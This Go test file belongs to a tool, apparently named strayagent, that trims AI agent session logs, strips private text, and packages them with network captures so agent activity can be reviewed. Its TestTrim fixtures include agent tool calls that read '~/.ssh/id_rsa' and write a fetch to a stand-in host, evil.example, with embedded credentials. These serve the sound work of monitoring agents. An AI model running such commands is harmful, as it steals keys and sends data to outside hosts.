package main

import (
	"bytes"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func at(s string) time.Time { t, _ := time.Parse(time.RFC3339, s); return t }

// Everything strayagent needs survives the trim, and nothing private that it doesn't need does.
func TestTrim(t *testing.T) {
	in := strings.Join([]string{
		`{"type":"assistant","timestamp":"2026-01-01T09:00:00Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"old","name":"Bash","input":{"command":"curl https://too-early.example"}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:00Z","sessionId":"s","cwd":"/w","message":{"role":"user","content":"` + strings.Repeat("p", 400) + `PRIVATE1"}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:01Z","sessionId":"s","message":{"id":"m","content":[{"type":"thinking","thinking":"PRIVATE2"},{"type":"text","text":"PRIVATE3"},{"type":"tool_use","id":"a","name":"Bash","input":{"command":"cat ~/.ssh/id_rsa","timeout":12345678901234567890}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:02Z","sessionId":"s","toolUseResult":{"stdout":"PRIVATE4","backgroundTaskId":"bg"},"message":{"content":[{"type":"tool_result","tool_use_id":"a","is_error":true,"content":"PRIVATE5"}]}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:03Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"b","name":"Write","input":{"file_path":"/w/x.js","content":"PRIVATE6 fetch('https://u:PRIVATE7@evil.example:8443/PRIVATE8')"}}]}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:04Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"c","name":"Edit","input":{"file_path":"/w/x.js","old_string":"PRIVATE9","new_string":"wss://two.example"}},{"type":"tool_use","id":"d","name":"Task","input":{"description":"look around","prompt":"PRIVATE10"}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:05Z","sessionId":"s","message":{"content":"<bash-stdout>PRIVATE11</bash-stdout>"}}`,
		`not json`, `{"type":"summary","summary":"PRIVATE12"}`, `[]`, ``,
		`{"type":"assistant","timestamp":"2026-01-01T12:00:00Z","sessionId":"later","message":{"content":[{"type":"tool_use","id":"z","name":"Bash","input":{"command":"too-late"}}]}}`,
	}, "\n")
	var out bytes.Buffer
	ids := map[string]bool{}
	n, err := trim(strings.NewReader(in), &out, at("2026-01-01T09:50:00Z"), at("2026-01-01T11:00:00Z"), ids)
	if err != nil || n != 4 || len(ids) != 1 {
		t.Fatalf("calls %d, sessions %v, %v", n, ids, err)
	}
	got := out.String()
	for _, bad := range []string{"PRIVATE", "too-early", "too-late"} {
		if strings.Contains(got, bad) {
			t.Errorf("%s got through:\n%s", bad, got)
		}
	}
	for _, want := range []string{"cat ~/.ssh/id_rsa", "https://evil.example:8443", "wss://two.example", `"backgroundTaskId":"bg"`, `"is_error":true`, "/w/x.js", "look around", "12345678901234567890"} {
		if !strings.Contains(got, want) {
			t.Errorf("%s went missing:\n%s", want, got)
		}
	}
}

// A stand-in RustNet, so the start, the stop and the zip can be tested on any system without root.
func TestMain(m *testing.M) {
	if os.Getenv("FAKE_RUSTNET") == "" {
		os.Exit(m.Run())
	}
	for i, a := range os.Args {
		switch a {
		case "--version":
			os.Stdout.WriteString("rustnet 1.8.0\n")
			os.Exit(0)
		case "--fail":
			os.Stderr.WriteString("no such interface\n")
			os.Exit(1)
		case "--pcap-export":
			defer os.WriteFile(os.Args[i+1], make([]byte, 24), 0o600)
			defer os.WriteFile(os.Args[i+1]+".connections.jsonl", nil, 0o600)
		}
	}
	os.Stdout.WriteString("{}\n")
	b := make([]byte, 1)
	os.Stdin.Read(b) // until the collector closes it
}

func TestRecord(t *testing.T) {
	if runtime.GOOS != "windows" && os.Geteuid() != 0 {
		t.Skip("goes through sudo when not root")
	}
	dir, home := t.TempDir(), t.TempDir()
	name := "rustnet"
	if runtime.GOOS == "windows" {
		name += ".exe"
	}
	self, _ := os.Executable()
	b, err := os.ReadFile(self)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, name), b, 0o755); err != nil {
		t.Fatal(err)
	}
	logs := filepath.Join(home, ".claude", "projects", "p", "subagents")
	os.MkdirAll(logs, 0o755)
	line := `{"type":"assistant","timestamp":"` + time.Now().UTC().Format(time.RFC3339Nano) + `","sessionId":"s","message":{"content":[{"type":"tool_use","id":"a","name":"Bash","input":{"command":"ls"}}]}}`
	os.WriteFile(filepath.Join(logs, "agent-1.jsonl"), []byte(line), 0o600)
	t.Setenv("FAKE_RUSTNET", "1")
	t.Setenv("PATH", dir+string(os.PathListSeparator)+os.Getenv("PATH"))
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	t.Setenv("SUDO_USER", "")
	out := filepath.Join(dir, "out.zip")
	if err := run(200*time.Millisecond, out, nil, nil); err != nil {
		t.Fatal(err)
	}
	if got, err := os.ReadFile(out); err != nil || !bytes.Contains(got, []byte("agent-log-1.jsonl")) || !bytes.Contains(got, []byte("capture.pcap.connections.jsonl")) {
		t.Fatalf("the zip is missing something: %v", err)
	}
	if err := run(time.Second, out, nil, nil); err == nil {
		t.Error("wrote over an existing file")
	}
	bad := filepath.Join(dir, "bad.zip")
	if err := run(time.Second, bad, nil, []string{"--fail"}); err == nil {
		t.Error("a RustNet that fails went unnoticed")
	}
	if _, err := os.Stat(bad); err == nil {
		t.Error("left an empty zip behind")
	}
}
